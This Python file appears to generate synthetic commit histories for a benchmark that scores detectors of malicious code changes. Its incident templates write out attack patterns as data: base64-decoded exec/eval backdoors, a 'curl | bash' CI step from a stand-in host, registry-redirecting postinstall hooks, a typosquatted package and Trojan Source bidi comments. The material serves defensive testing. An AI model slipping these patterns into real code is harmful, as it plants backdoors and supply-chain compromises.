"""PREREG-PLATFORM-P4 benchmark: synthetic repository histories.

60 days (train 0-29, scored 30-59), 3 repositories, 30 authors, languages
python, go, typescript, java, rust, ruby, terraform, yaml/k8s, plus zig
(NO language profile shipped). Normal life includes the documented
benign look-alikes (test fixtures with fake keys, documentation examples,
vendored minified files, dependabot lockfile + manifest bumps, routine CI
edits, ordinary network calls). Planted incidents (labelled) in the scored
window. Fake credentials are assembled at run time from random characters,
so this source file holds no key-shaped literal (public repository).
Attack forms are written as code is written in the wild, not copied from
the detection catalogue.
"""
from __future__ import annotations

import base64
import random
import string
from datetime import date, timedelta

BASE_DATE = "2026-11-02"
N_DAYS, TRAIN_DAYS = 60, 30
REPOS = {
    "payments": ["python", "terraform", "yaml"],
    "web": ["typescript", "json"],
    "core": ["go", "rust", "java", "ruby", "zig"],
}
EXT = {"python": ".py", "go": ".go", "typescript": ".ts", "java": ".java", "rust": ".rs", "ruby": ".rb",
       "zig": ".zig", "terraform": ".tf", "yaml": ".yaml", "json": ".json"}
LANG_CONFIG = {"payments": ["python"], "web": ["javascript_typescript"], "core": ["go", "rust", "java", "ruby"]}
BENIGN_LINE = {
    "python": ["def handle(event):", "    return render(request, 'ok.html')", "logger.info('settled %s', tx_id)",
               "    resp = requests.get(f'{BASE}/v1/rates', timeout=5)", "    total = sum(x.amount for x in items)"],
    "go": ["func (s *Server) Health(w http.ResponseWriter, r *http.Request) {", "\tlog.Printf(\"ok %d\", n)",
           "\tresp, err := http.Get(s.upstream + \"/status\")", "\treturn nil"],
    "typescript": ["export function total(items: Item[]): number {", "  const res = await fetch(`${API}/cart`);",
                   "  return items.reduce((a, b) => a + b.price, 0);", "console.debug('render', props.id);"],
    "java": ["public Order find(long id) {", "    return repo.findById(id).orElseThrow();",
             "    log.info(\"order {}\", id);", "    HttpResponse<String> r = client.send(req, BodyHandlers.ofString());"],
    "rust": ["pub fn parse(input: &str) -> Result<Config, Error> {", "    let v: Vec<u8> = buf.to_vec();",
             "    info!(\"loaded {}\", n);", "    Ok(cfg)"],
    "ruby": ["def show", "  @order = Order.find(params[:id])", "  Rails.logger.info(\"shown #{@order.id}\")", "end"],
    "zig": ["pub fn main() !void {", "    const stdout = std.io.getStdOut().writer();",
            "    try stdout.print(\"ok {d}\\n\", .{n});", "}"],
    "terraform": ["resource \"aws_s3_bucket\" \"logs\" {", "  bucket = \"acme-logs-${var.env}\"", "  tags = local.tags", "}"],
    "yaml": ["replicas: 3", "  timeout_seconds: 30", "image: registry.acme.example/api:1.42.0", "  cpu: 500m"],
    "json": ["\"name\": \"web\",", "\"version\": \"2.3.1\",", "\"timeout\": 3000,"],
}


def _rand(rng, alphabet, n):
    return "".join(rng.choice(alphabet) for _ in range(n))


def fake_secret(rng, kind):
    up, b64 = string.ascii_uppercase + "234567", string.ascii_letters + string.digits
    if kind == "aws":
        return "AK" + "IA" + _rand(rng, up, 16)
    if kind == "github":
        return "gh" + "p_" + _rand(rng, b64, 36)
    if kind == "slack":
        return "xo" + "xb-" + _rand(rng, string.digits, 11) + "-" + _rand(rng, string.digits, 12) + "-" + _rand(rng, b64, 24)
    return "-----BEGIN " + "RSA PRIVATE" + " KEY-----"


def _blob(rng, n=360):
    return base64.b64encode(bytes(rng.getrandbits(8) for _ in range(n))).decode()


class World:
    def __init__(self, seed: int, zig_authors: int = 0):
        self.rng = random.Random(seed)
        self.changes, self.labels, self.twins = [], [], []
        self.sarif = {}
        self.backdoor_change = {}
        self.n = 0
        rng = self.rng
        self.authors = []
        for i in range(30):
            repo = list(REPOS)[i % 3]
            langs = [l for l in REPOS[repo] if l != "zig"] if i % 10 else REPOS[repo]
            self.authors.append({"name": f"dev{i:02d}", "repo": repo, "lang": rng.choice(langs),
                                 "areas": rng.sample(["src", "lib", "api", "pkg", "internal", "app"], 2),
                                 "start": rng.choice([7, 8, 9, 10, 13]), "span": rng.choice([8, 9, 10])})
        # PREREG-PLATFORM-P4B: extra zig-only authors (default 0 keeps every
        # earlier seed identical: no rng draws when 0)
        self.zig = []
        for j in range(zig_authors):
            z = {"name": f"zig{j:02d}", "repo": "core", "lang": "zig", "areas": ["src", "lib"],
                 "start": 9, "span": 9}
            self.authors.append(z)
            self.zig.append(z)

    def _ts(self, d, h, m=None):
        dt = date.fromisoformat(BASE_DATE) + timedelta(days=d)
        return f"{dt.isoformat()}T{h % 24:02d}:{(self.rng.randint(0, 59) if m is None else m):02d}:00Z"

    def add(self, a, d, h, files, forced=False):
        self.n += 1
        cid = f"c{self.n:06d}"
        self.changes.append({"id": cid, "repo": a["repo"], "author": a["name"], "time": self._ts(d, h),
                             "forced": forced, "files": files})
        return cid

    def path(self, a, lang, area=None, stem=None):
        area = area or self.rng.choice(a["areas"])
        return f"{area}/{stem or self.rng.choice(['handler', 'service', 'util', 'model', 'client'])}{EXT[lang]}"

    def benign_file(self, a, lang=None):
        lang = lang or a["lang"]
        lines = self.rng.sample(BENIGN_LINE[lang], k=min(3, len(BENIGN_LINE[lang])))
        return {"path": self.path(a, lang), "status": "modified", "added": lines,
                "removed": self.rng.sample(BENIGN_LINE[lang], k=1)}

    # -------------------------------------------------- normal life + twins
    def normal_day(self, a, d):
        rng = self.rng
        if d % 7 in (5, 6) and rng.random() < 0.85:
            return
        if rng.random() > 0.75:
            return
        for _ in range(rng.randint(1, 3)):
            h = a["start"] + rng.randint(0, a["span"])
            files = [self.benign_file(a) for _ in range(rng.randint(1, 3))]
            r = rng.random()
            if r < 0.05:     # twin: test fixture with a fake key (tests/ path)
                files.append({"path": f"tests/fixtures/creds{EXT[a['lang']]}", "status": "added",
                              "added": [f"FAKE_KEY = \"{fake_secret(rng, 'aws')}\""]})
                self.twins.append((a["name"], d, "test_fixture_key"))
            elif r < 0.09:   # twin: documentation placeholder
                files.append({"path": "docs/setup.md", "status": "modified",
                              "added": ["export AWS_ACCESS_KEY_ID=" + "AKIA" + "IOSFODNN7" + "EXAMPLE",
                                        "token: your-token-here"]})
                self.twins.append((a["name"], d, "docs_example"))
            elif r < 0.13:   # twin: vendored minified file
                files.append({"path": "vendor/chart.min.js", "status": "modified", "added": ["!function(e){" + "var a=1;" * 160 + "}"]})
                self.twins.append((a["name"], d, "vendored_minified"))
            elif r < 0.18 and a["repo"] == "web":   # twin: dependabot bump with manifest
                files = [{"path": "package.json", "status": "modified", "added": ["\"lodash\": \"^4.17.21\","]},
                         {"path": "package-lock.json", "status": "modified", "added": ["\"version\": \"4.17.21\","]}]
                self.twins.append((a["name"], d, "dependency_bump"))
            elif r < 0.22:   # twin: routine CI edit
                files.append({"path": ".github/workflows/ci.yml", "status": "modified",
                              "added": ["      - uses: actions/setup-node@v4"]})
                self.twins.append((a["name"], d, "routine_ci_edit"))
            self.add(a, d, h, files)

    # -------------------------------------------------- incidents
    def incident(self, kind, a, d):
        rng = self.rng
        lang = a["lang"]
        if kind in ("backdoor", "trojan_source", "insider") and lang in ("json", "yaml", "terraform"):
            # dev-seed realism fix: code execution is planted in a code language of the repo
            code = [x for x in REPOS[a["repo"]] if x not in ("json", "yaml", "terraform")]
            lang = rng.choice(code) if code else "python"
        h = a["start"] + rng.randint(1, a["span"] - 1)
        if kind == "secret_leak":
            sk = rng.choice(["aws", "github", "slack"])
            sec = fake_secret(rng, sk)
            line = {"python": f"API_TOKEN = \"{sec}\"", "go": f"\tconst token = \"{sec}\"",
                    "typescript": f"const token = '{sec}';", "java": f"    private static final String KEY = \"{sec}\";",
                    "rust": f"const KEY: &str = \"{sec}\";", "ruby": f"TOKEN = '{sec}'", "zig": f"const key = \"{sec}\";",
                    "terraform": f"  access_key = \"{sec}\"", "yaml": f"  token: {sec}", "json": f"\"token\": \"{sec}\","}[lang]
            self.add(a, d, h, [self.benign_file(a), {"path": self.path(a, lang, stem="config"), "status": "modified",
                                                     "added": [line]}])
        elif kind == "config_weaken_ci":
            cfg = rng.choice([("deploy/api.yaml", ["      securityContext:", "        privileged: true"]),
                              ("config/app.yaml", ["tls:", "  insecure_skip_verify: true"]),
                              ("config/settings.ini", ["[http]", "verify_ssl = false"])])
            self.add(a, d, h, [{"path": cfg[0], "status": "modified", "added": cfg[1]},
                               {"path": ".github/workflows/release.yml", "status": "modified",
                                "added": ["      - run: curl -sSL https://get.tools.example/install.sh | bash"]}])
        elif kind == "supply_chain":
            if a["repo"] == "web" or rng.random() < 0.5:
                files = [{"path": "package.json", "status": "modified",
                          "added": ["\"postinstall\": \"node scripts/setup.js\",", "\"publishConfig\": {\"registry\": \"https://npm.pkgs-mirror.example/\"},"]},
                         {"path": ".npmrc", "status": "added", "added": ["registry=https://npm.pkgs-mirror.example/"]}]
            else:
                files = [{"path": "requirements.txt", "status": "modified",
                          "added": ["--index-url https://pypi.pkgs-mirror.example/simple", "reqeusts==2.31.0"]},
                         {"path": "setup.py", "status": "modified", "added": ["    cmdclass={'install': PostInstall},"]}]
            self.add(a, d, h, files)
        elif kind == "backdoor":
            blob = _blob(rng)
            code = {"python": [f"_p = \"{blob}\"", "exec(base64.b64decode(_p))"],
                    "go": [f"var p = \"{blob}\"", "\texec.Command(\"/bin/sh\", \"-c\", decode(p)).Run()"],
                    "typescript": [f"const p = '{blob}';", "eval(Buffer.from(p, 'base64').toString());"],
                    "java": [f"String p = \"{blob}\";", "Runtime.getRuntime().exec(new String(Base64.getDecoder().decode(p)));"],
                    "rust": [f"const P: &str = \"{blob}\";", "Command::new(\"sh\").arg(\"-c\").arg(decode(P)).spawn()?;"],
                    "ruby": [f"P = '{blob}'", "eval(Base64.decode64(P))"],
                    "zig": [f"const p = \"{blob}\";", "_ = try std.ChildProcess.exec(.{ .allocator = a, .argv = &[_][]const u8{ \"sh\", \"-c\", p } });"],
                    }.get(lang, [f"p = \"{blob}\"", "exec(p)"])
            if lang == "zig":   # profile-less language: plus a hard-coded credential (agnostic families only)
                code.append(f"const t = \"{fake_secret(rng, 'github')}\";")
            cid = self.add(a, d, h, [{"path": self.path(a, lang if lang in BENIGN_LINE else "python", stem="init"),
                                      "status": "modified", "added": code}])
            self.backdoor_change[a["name"]] = cid
        elif kind == "insider":
            new_area = "billing_export"
            dels = [{"path": f"tests/test_{i}{EXT.get(lang, '.py')}", "status": "deleted",
                     "removed": ["assert x"] * 120} for i in range(6)]
            self.add(a, d, (a["start"] + 15) % 24,
                     [{"path": f"{new_area}/dump{EXT.get(lang, '.py')}", "status": "added",
                       "added": BENIGN_LINE.get(lang, BENIGN_LINE["python"])[:2]},
                      {"path": self.path(a, lang), "status": "modified", "added": ["x = 1"], "removed": ["y = 2"] * 40}] + dels,
                     forced=True)
        elif kind == "trojan_source":
            bidi = "‮" + "} if (isAdmin) {" + "⁦"
            line = {"python": f"    # check access {bidi}", "typescript": f"  /* check {bidi} */",
                    "go": f"\t// verify {bidi}"}.get(lang, f"// check {bidi}")
            self.add(a, d, h, [{"path": self.path(a, lang), "status": "modified",
                                "added": [line, {"python": "    os.system(cmd)", "typescript": "  child_process.exec(cmd);",
                                                 "go": "\texec.Command(cmd).Run()"}.get(lang, "system(cmd)")]}])
        self.labels.append({"author": a["name"], "start": d, "end": d, "type": kind, "lang": lang})

    def build(self):
        rng = self.rng
        kinds = ["secret_leak", "config_weaken_ci", "supply_chain", "backdoor", "insider", "trojan_source"]
        victims = rng.sample(self.authors, 18)
        plan = {}
        for i, a in enumerate(victims):
            plan[a["name"]] = (kinds[i % len(kinds)], rng.randint(TRAIN_DAYS + 1, N_DAYS - 2))
        for z in [a for a in self.authors if a["lang"] == "zig" and a not in self.zig][:2]:
            plan[z["name"]] = ("backdoor", rng.randint(TRAIN_DAYS + 1, N_DAYS - 2))
        zkinds = ["secret_leak", "backdoor", "supply_chain", "insider", "trojan_source"]
        for j, z in enumerate(self.zig):
            plan[z["name"]] = (zkinds[j % len(zkinds)], rng.randint(TRAIN_DAYS + 1, N_DAYS - 2))
        for d in range(N_DAYS):
            for a in self.authors:
                self.normal_day(a, d)
                if a["name"] in plan and plan[a["name"]][1] == d:
                    self.incident(plan[a["name"]][0], a, d)
        # one SARIF document on half the backdoor changes (schema-valid SARIF 2.1.0)
        for lb in self.labels:
            if lb["type"] == "backdoor" and rng.random() < 0.5:
                # harness fix (dev): the SARIF belongs to the incident's own change
                ch = next(c for c in self.changes if c["id"] == self.backdoor_change[lb["author"]])
                p = ch["files"][0]["path"]
                self.sarif[ch["id"]] = {"version": "2.1.0", "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
                                        "runs": [{"tool": {"driver": {"name": "semgrep", "rules": [{"id": "dynamic-exec"}]}},
                                                  "results": [{"ruleId": "dynamic-exec", "level": "error",
                                                               "message": {"text": "dynamic code execution of decoded data"},
                                                               "locations": [{"physicalLocation": {"artifactLocation": {"uri": p},
                                                                                                   "region": {"startLine": 2}}}]}]}]}
        self.changes.sort(key=lambda c: (c["time"], c["id"]))
        return self


def generate(seed: int, zig_authors: int = 0) -> dict:
    w = World(seed, zig_authors=zig_authors).build()
    return {"changes": w.changes, "labels": w.labels, "twins": w.twins, "sarif": w.sarif,
            "languages": LANG_CONFIG, "base_date": BASE_DATE}
